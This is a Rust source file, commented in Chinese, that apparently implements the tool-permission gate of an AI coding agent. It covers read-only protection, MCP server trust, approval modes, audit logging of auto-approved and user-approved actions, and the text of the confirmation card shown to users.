/// 走 Ask 的后果是用户点一下"允许"就破了只读保护（而且 shell 工具内部还有第二道门
/// 会再问一次）。只读保护的语义是"这次根本不做"，所以只能硬拒。
pub fn read_only_deny_reason(tool: &str, input: &Value, facts: &PreparedFacts) -> Option<String> {
    use crate::core::tools::framework::registry::ToolRegistry;

    // 1. 写工具
    if ToolRegistry::is_write_tool_name(tool) {
        // 命令类要细分：只读命令仍然放行，否则只读保护会把"看一下 git log"也一起禁掉
        if tool == "RunCommand" {
            // 后台模式先于只读命令判定：起服务本身就是状态改变，只读命令也不放行
            // （沿用原 StartBackgroundCommand 的口径，2026-11-20 合并后由入参派生）
            if input["run_in_background"].as_bool().unwrap_or(false) {
                return Some(
                    "只读保护已开启：本会话不允许启动后台服务（长周期、影响面大于一次命令）。"
                        .to_string(),
                );
            }
            if facts.command_is_readonly {
                return None;
            }
            let command = input["command"].as_str().unwrap_or("").trim();
            return Some(format!(
                "只读保护已开启：命令「{}」不是只读命令，本会话不允许执行。",
                command
            ));
        }
        return Some(format!(
            "只读保护已开启：{}（{}）会改动工作区，本会话不允许。",
            facts.class.map(|c| c.label()).unwrap_or("写操作"),
            tool
        ));
    }

    // 2. 派子代理
    if matches!(tool, "RunSubagent" | "RunSubagentsSequentially") {
        return Some(
            "只读保护已开启：本会话不允许派子代理（子代理内层固定编辑模式，写工具对它全量可见）。"
                .to_string(),
        );
    }

    // 3. 外部 MCP 服务调用
    if facts.class == Some(ToolClass::ExternalService) {
        return Some(format!(
            "只读保护已开启：外部 MCP 服务（{}）可能产生不可回滚的外部副作用，本会话不允许执行。",
            tool
        ));
    }

    None
}

/// 按服务信任状态构造 MCP 的「本项目允许」授权键（纯函数，便于测试）：
/// - 已信任服务：整服务级键（`mcp_server` + 服务名），一次点击放行该服务的全部工具；
/// - 未信任服务：单工具级键（`mcp_tool` + 完整工具名），精细放行单个工具；
///   若此前给已信任服务授予过整服务键、之后又取消信任，因查找键切回 `mcp_tool`，整服务键自动失效。
fn mcp_allowance_keys(tool: &str, server_name: Option<&str>, trusted: bool) -> Vec<AllowanceKey> {
    if trusted {
        if let Some(srv) = server_name {
            return vec![AllowanceKey {
                kind: ALLOWANCE_KIND_MCP_SERVER,
                scope: srv.to_string(),
                label: format!("本项目允许调用 MCP 服务 {} 的全部工具", srv),
            }];
        }
    }
    vec![AllowanceKey {
        kind: ALLOWANCE_KIND_MCP_TOOL,
        scope: tool.to_string(),
        label: format!("本项目允许调用 MCP 工具 {}", tool),
    }]
}

/// 从 MCP 工具名或资源工具入参中提取所属 MCP 服务名（用于查询该服务是否已被用户信任）
fn extract_mcp_server_name(tool: &str, input: &Value) -> Option<String> {
    if let Some(rest) = tool.strip_prefix(crate::core::mcp::MCP_TOOL_PREFIX) {
        return rest.split("__").next().map(str::to_string);
    }
    if matches!(
        tool,
        "ConnectMcpServer" | "ListMcpResources" | "ReadMcpResource"
    ) {
        return input["server"]
            .as_str()
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_string);
    }
    None
}

/// 执行前权限判定结果：区分放行（可选携带用户审批附言）与阻断。
pub enum EnforceResult {
    /// 放行执行；若用户在点「允许」时填写了附言，工具执行完后应追加到 tool_result 末尾回灌给模型。
    Allow { user_note: Option<String> },
    /// 拒绝或中断：不执行工具，直接把阻断结果回灌给模型。
    Block(super::ToolCallResult),
}

/// 执行前判定：返回 `EnforceResult::Block` 表示**不要执行**，把这段文本作为工具结果回灌给模型；
/// 返回 `EnforceResult::Allow` 表示放行（可附带用户在审批卡里写的附言）。
pub async fn enforce(
    app: &tauri::AppHandle,
    session_id: &str,
    tool: &str,
    input: &Value,
    agent_type: &str,
) -> EnforceResult {
    let manager = app.state::<crate::core::runtime::SessionManager>();
    let ctx = manager.get_or_create(session_id).await;
    let mut facts = prepare_facts(&ctx, tool, input).await;

    // 外部 MCP 服务：补查服务信任状态，按两层粒度生成「本项目允许」授权键
    if facts.class == Some(ToolClass::ExternalService) {
        let server_name = extract_mcp_server_name(tool, input);
        let trusted = if let (Some(mcp_state), Some(srv)) = (
            app.try_state::<crate::core::mcp::McpManagerState>(),
            server_name.as_deref(),
        ) {
            mcp_state.0.is_server_trusted(srv).await
        } else {
            false
        };
        facts.mcp_trusted = trusted;
        facts.allowance = mcp_allowance_keys(tool, server_name.as_deref(), trusted);
    }

    // ── 只读保护（用户显式开关，优先级最高）──
    // 放在档位判定之前：档位回答的是"要不要问用户"，只读保护回答的是"根本不许做"。
    // 这是它相对"规划模式"的关键差别——不看 work_mode，所以 SwitchWorkMode 也绕不过。
    if ctx.read_only_enabled().await {
        if let Some(reason) = read_only_deny_reason(tool, input, &facts) {
            println!("[JARVIS] 只读保护拦截：工具={} 原因={}", tool, reason);
            return EnforceResult::Block(super::ToolCallResult::blocked(format!(
                "{}\n不要换等价写法重试；确实需要改动，请让用户先关掉只读保护开关。",
                reason
            )));
        }
    }

    // 档位字符串 → 枚举走唯一入口 `ApprovalMode::from_str`（与 `sweep_pending_on_mode_change` 同源）
    let mode = ApprovalMode::from_str(ctx.approval_mode.lock().await.as_str());

    let decision = policy::judge(tool, mode, &facts.to_input());

    match decision.outcome {
        Outcome::Allow => {
            // 审计（2026-09-18 A；2026-11 扩到完全批准档）：`帮我批准`/`完全批准`档下
            // 静默放行不留痕 = 事后无法追溯。只记这一类（非只读、非只读保护拦截），
            // 只读命令每轮几百条全是噪音不记。危险警示命令不会走到这里（仍 Ask），
            // 所以这里覆盖的就是"真正没弹卡的那批"。
            // 审计口径必须与 judge 一致：完全批准覆盖的类别更多（删除/改名/后台），
            // 且只被破坏性警示拦住。若仍用 auto 档的旧条件，会出现"判定放行了、审计没记"
            // 的黑洞（完全批准下的删除与带普通警示的命令就是两例）。
            let auto_approved_class = facts
                .class
                .map(|c| match mode {
                    ApprovalMode::FullApprove => c.auto_approved_in_full_mode(),
                    _ => c.auto_approved_in_auto_mode(),
                })
                .unwrap_or(false);
            let warning_blocks = match mode {
                ApprovalMode::FullApprove => facts.destructive_warning,
                _ => facts.warning.is_some(),
            };
            let full_approve_outside_read =
                mode == ApprovalMode::FullApprove && !facts.out_of_workspace.is_empty();
            let full_approve_outside_toolchain =
                mode == ApprovalMode::FullApprove && !facts.outside_toolchain_paths.is_empty();
            if full_approve_outside_read
                || full_approve_outside_toolchain
                || (matches!(mode, ApprovalMode::AutoApprove | ApprovalMode::FullApprove)
                    && !facts.command_is_readonly
                    && auto_approved_class
                    && !warning_blocks)
            {
                // 档位不同 → action 不同：审计流水要能直接看出"这条静默放行凭的是哪一档"，
                // 完全批准比帮我批准宽得多，两者混记成 auto_approve 事后就分不清了。
                let action = match mode {
                    ApprovalMode::FullApprove => {
                        super::permission_audit_logger::ACTION_FULL_APPROVE
                    }
                    _ => super::permission_audit_logger::ACTION_AUTO_APPROVE,
                };
                super::permission_audit_logger::permission_audit_logger().log_decision(
                    super::permission_audit_logger::PermissionDecisionLog {
                        session_id,
                        agent_type,
                        tool,
                        kind: facts.allowance.first().map(|k| k.kind),
                        scope: facts.allowance.first().map(|k| k.scope.as_str()),
                        action,
                        // 普通警示放行也把文案带进流水：事后能看出"当时提醒了什么"。
                        warning: facts.warning.as_deref(),
                    },
                );
            }
            EnforceResult::Allow { user_note: None }
        }
        Outcome::Deny => {
            println!(
                "[JARVIS] 权限判定拒绝：工具={} 原因={}",
                tool, decision.reason
            );
            EnforceResult::Block(super::ToolCallResult::blocked(format!(
                "这个操作被系统拒绝，不能执行：{}\n不要换等价写法重试；改用其他方案，或向用户说明受阻点。",
                decision.reason
            )))
        }
        Outcome::Ask => {
            // "危险命令警示命中"或"方案 B：非只读命令引用意图不明外部路径"均刻意**每次都要问**，
            // 且**不给会话/项目级持久化允许**：递归强删或无法判断读写边界的外部路径，
            // 不能因为一次点击就永久放开。
            let has_opaque_outside = !facts.outside_opaque_paths.is_empty();
            let opaque_warning = "该非只读命令引用了项目目录外路径，静态分析无法确认不会产生外部副作用；此操作每次都需要人工批准，无法用「本项目允许」。";
            let effective_warning: Option<String> = match (&facts.warning, has_opaque_outside) {
                (Some(existing), true) => Some(format!("{}\n{}", existing, opaque_warning)),
                (None, true) => Some(opaque_warning.to_string()),
                (existing, false) => existing.clone(),
            };
            let keys: Vec<AllowanceKey> =
                if policy::ask_always_repeated(facts.warning.is_some()) || has_opaque_outside {
                    Vec::new()
                } else {
                    facts.allowance.clone()
                };

            // ① 本会话已允许过"这个操作类别 + 这个范围" → 直接放行。
            //    链式命令多把键：**全部**被允许才放行（只授权了第一段不算）。
            if !keys.is_empty() {
                let covered: Vec<(String, String)> = keys
                    .iter()
                    .map(|k| (k.kind.to_string(), k.scope.clone()))
                    .collect();
                if ctx.allowance_covers_all(&covered).await {
                    super::permission_audit_logger::permission_audit_logger().log_decision(
                        super::permission_audit_logger::PermissionDecisionLog {
                            session_id,
                            agent_type,
                            tool,
                            kind: covered.first().map(|(kind, _)| kind.as_str()),
                            scope: covered.first().map(|(_, scope)| scope.as_str()),
                            action: super::permission_audit_logger::ACTION_KEY_HIT,
                            warning: effective_warning.as_deref(),
                        },
                    );
                    return EnforceResult::Allow { user_note: None };
                }
            }

            // ② 弹窗问用户。把键一并交过去：一是让前端知道"本次会话都允许"是否真有
            //    明确含义（没键就别显示这个按钮），二是用户点了之后能据此消化积压。
            let message = build_permission_message(
                tool,
                input,
                &facts,
                &keys,
                effective_warning.as_deref(),
                &decision.reason,
                agent_type,
            );
            let pending_keys: Vec<(String, String)> = keys
                .iter()
                .map(|k| (k.kind.to_string(), k.scope.clone()))
                .collect();
            // 带上发起来源（工具名 + 原始入参）：切档位时清扫逻辑据此按新档位重放判定，
            // 自动消化"新档位下根本不用问"的挂起卡（见 sweep_pending_on_mode_change）
            let decision = super::permission::request_permission_with_origin(
                app,
                session_id,
                &message,
                PermissionKind::Tool,
                pending_keys,
                Some((tool, input)),
                effective_warning.as_deref(),
            )
            .await;
            // 审计：弹卡后的每一次人工决策都留痕（允许一次/会话允许/拒绝）。
            // 键信息提前转 owned——AllowSession 分支会 move keys，引用活不到分支内。
            let audit = super::permission_audit_logger::permission_audit_logger();
            let audit_key: Option<(String, String)> =
                keys.first().map(|k| (k.kind.to_string(), k.scope.clone()));
            let (audit_kind, audit_scope) = match &audit_key {
                Some((k, s)) => (Some(k.as_str()), Some(s.as_str())),
                None => (None, None),
            };
            match decision {
                PermissionDecision::Allow { feedback } => {
                    audit.log_decision(super::permission_audit_logger::PermissionDecisionLog {
                        session_id,
                        agent_type,
                        tool,
                        kind: audit_kind,
                        scope: audit_scope,
                        action: super::permission_audit_logger::ACTION_ALLOW,
                        warning: effective_warning.as_deref(),
                    });
                    EnforceResult::Allow {
                        user_note: feedback,
                    }
                }
                PermissionDecision::AllowSession { feedback } => {
                    // 链式命令：一次点击把各段的键都登记（用户看到的是"同时登记以下范围"）
                    for k in &keys {
                        grant_session_allowance(app, session_id, k.kind, &k.scope, k.label.clone())
                            .await;
                    }
                    audit.log_decision(super::permission_audit_logger::PermissionDecisionLog {
                        session_id,
                        agent_type,
                        tool,
                        kind: audit_kind,
                        scope: audit_scope,
                        action: super::permission_audit_logger::ACTION_ALLOW_SESSION,
                        warning: effective_warning.as_deref(),
                    });
                    EnforceResult::Allow {
                        user_note: feedback,
                    }
                }
                other => {
                    audit.log_decision(super::permission_audit_logger::PermissionDecisionLog {
                        session_id,
                        agent_type,
                        tool,
                        kind: audit_kind,
                        scope: audit_scope,
                        action: super::permission_audit_logger::ACTION_REJECT,
                        warning: effective_warning.as_deref(),
                    });
                    EnforceResult::Block(super::ToolCallResult::blocked(format!(
                        "这个操作没有执行：{}",
                        other.model_note()
                    )))
                }
            }
        }
    }
}

/// 弹窗文案：要做什么、对什么做、为什么问、以及"本次会话都允许"会允许到什么范围
///
/// 输出是"第一行=动作，其余=明细"的朴素结构，前端按行渲染，避免一坨长句：
///
/// ```text
/// 需要确认：删除文件
/// C:\...\permission-test\trash.txt
/// 工具：DeleteFile
/// 风险提示：⚠ 检测到递归删除操作
/// 允许范围：在 C:\...\permission-test 里删除文件
/// ```
///
/// "允许范围"这一行是给用户做决定用的，必须说清**类别 + 范围**，不能只写工具名：
/// 授权粒度是按类别合并的（例如"改项目文件"同时覆盖新建/编辑/改名）。
fn build_permission_message(
    tool: &str,
    input: &Value,
    facts: &PreparedFacts,
    effective_keys: &[AllowanceKey],
    effective_warning: Option<&str>,
    reason: &str,
    agent_type: &str,
) -> String {
    let is_outside_read = !facts.out_of_workspace.is_empty()
        && (matches!(facts.class, Some(ToolClass::ReadOnly))
            || (matches!(facts.class, Some(ToolClass::RunCommand)) && facts.command_is_readonly));
    let is_outside_opaque = !facts.outside_opaque_paths.is_empty();
    let is_outside_toolchain = !facts.outside_toolchain_paths.is_empty();
    let action = if is_outside_opaque {
        "非只读命令引用项目外路径"
    } else if is_outside_read {
        "跨目录读取项目外路径"
    } else if is_outside_toolchain {
        "使用项目外工具链/脚本"
    } else {
        facts.class.map(|c| c.label()).unwrap_or("操作")
    };
    let target = if is_outside_opaque {
        facts.outside_opaque_paths.join(", ")
    } else if is_outside_read {
        facts.out_of_workspace.join(", ")
    } else if is_outside_toolchain {
        facts.outside_toolchain_paths.join(", ")
    } else {
        facts
            .targets
            .first()
            .cloned()
            .unwrap_or_else(|| "（无具体路径）".to_string())
    };
    // 动作（第一行）
    let mut msg = format!("需要确认：{}", action);
    // 明细：对象 → 命令（如有）→ 工具 → 风险提示 → 允许范围 → 来源
    msg.push_str(&format!("\n{}", target));
    if tool == "RunCommand" {
        if let Some(cmd) = input["command"]
            .as_str()
            .map(str::trim)
            .filter(|s| !s.is_empty())
        {
            msg.push_str(&format!("\n命令：{}", cmd));
        }
    }
    msg.push_str(&format!("\n工具：{}", tool));
    if facts.class == Some(ToolClass::ExternalService) {
        if let Some(srv) = extract_mcp_server_name(tool, input) {
            msg.push_str(&format!("\nMCP 服务：{}", srv));
        }
        let args_preview = serde_json::to_string(input).unwrap_or_default();
        if !args_preview.is_empty() && args_preview != "{}" {
            let clipped: String = args_preview.chars().take(240).collect();
            msg.push_str(&format!("\n入参：{}", clipped));
        }
        msg.push_str("\n注意：此操作由外部 MCP 服务执行，不经过项目快照，无法回滚。");
    }
    let _ = reason;
    if let Some(warning) = effective_warning {
        msg.push_str(&format!("\n风险提示：{}", warning));
        // 危险命令 / 语义不明外部路径每次都问，卡片上提前说清（避免用户找「本项目允许」按钮）
        if !warning.contains("无法用「本项目允许」") {
            msg.push_str("\n此命令每次都需要人工批准，无法用「本项目允许」。");
        }
    }
    // 允许范围：链式命令、多目录跨读或组合授权可能有多把键，一次「本项目允许」会把各键一起登记
    if !effective_keys.is_empty() {
        if effective_keys.len() == 1 {
            msg.push_str(&format!("\n允许范围：{}", effective_keys[0].label));
        } else {
            msg.push_str("\n允许范围（点一次会同时登记以下范围）：");
            for key in effective_keys {
                msg.push_str(&format!("\n· {}", key.label));
            }
        }
    }
    // 子代理来源现在带类型后缀（"subagent:<role>"，如 subagent:explore），按前缀判断
    if agent_type.starts_with("subagent") {
        msg.push_str("\n来源：子代理（并行任务）发起");
    }
    msg
}
